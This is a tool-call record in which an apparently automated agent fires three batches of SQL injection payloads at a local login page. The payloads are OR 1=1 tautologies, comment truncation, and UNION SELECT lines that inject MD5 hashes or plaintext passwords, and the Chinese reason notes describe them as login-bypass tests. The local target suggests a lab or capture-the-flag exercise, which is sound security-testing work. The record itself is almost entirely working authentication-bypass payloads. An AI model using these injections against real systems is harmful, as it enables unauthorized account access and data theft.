# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_or_injection","params":{"concurrent":1,"form":{"password":"x","submit":"Login","username":"{{params(u)}}"},"fuzztag":true,"max-requests":5,"method":"POST","timeout":20,"url":"http://127.0.0.1:32938/index.php","variables":{"u":["admin' OR 1=1 -- -","admin'#","admin' -- -","admin' AND '1'='1","admin' AND 1=1#"]}},"reason":"测试 OR/注释类用户名校验绕过","tool_name":"do_http_request"},{"identifier":"password_param_injection","params":{"concurrent":1,"form":{"password":"{{params(p)}}","submit":"Login","username":"admin"},"fuzztag":true,"max-requests":5,"method":"POST","timeout":20,"url":"http://127.0.0.1:32938/index.php","variables":{"p":["' OR '1'='1","' OR 1=1 -- -","7d39307ae824e70052c0aa16816a9b16","x' OR '1'='1","'='"]}},"reason":"测试 password 参数是否可注入绕过","tool_name":"do_http_request"},{"identifier":"union_md5_values","params":{"concurrent":1,"form":{"password":"{{params(p)}}","submit":"Login","username":"{{params(u)}}"},"fuzztag":true,"max-requests":5,"method":"POST","timeout":20,"url":"http://127.0.0.1:32938/index.php","variables":{"p":["pass1234","7d39307ae824e70052c0aa16816a9b16","pass1234","7d39307ae824e70052c0aa16816a9b16","pass"],"u":["x' UNION SELECT MD5('pass1234') -- -","x' UNION SELECT '7d39307ae824e70052c0aa16816a9b16' -- -","x' UNION SELECT 'pass1234' -- -","x' UNION SELECT 0x3764333933303761653832346537303035326330616131363831366139623136 -- -","x' UNION SELECT MD5('pass')#"]}},"reason":"用 UNION 注入控制返回行，验证服务端是否比较 md5(输入) 或明文","tool_name":"do_http_request"}],"identifier":"three_login_bypass_batches"}
```

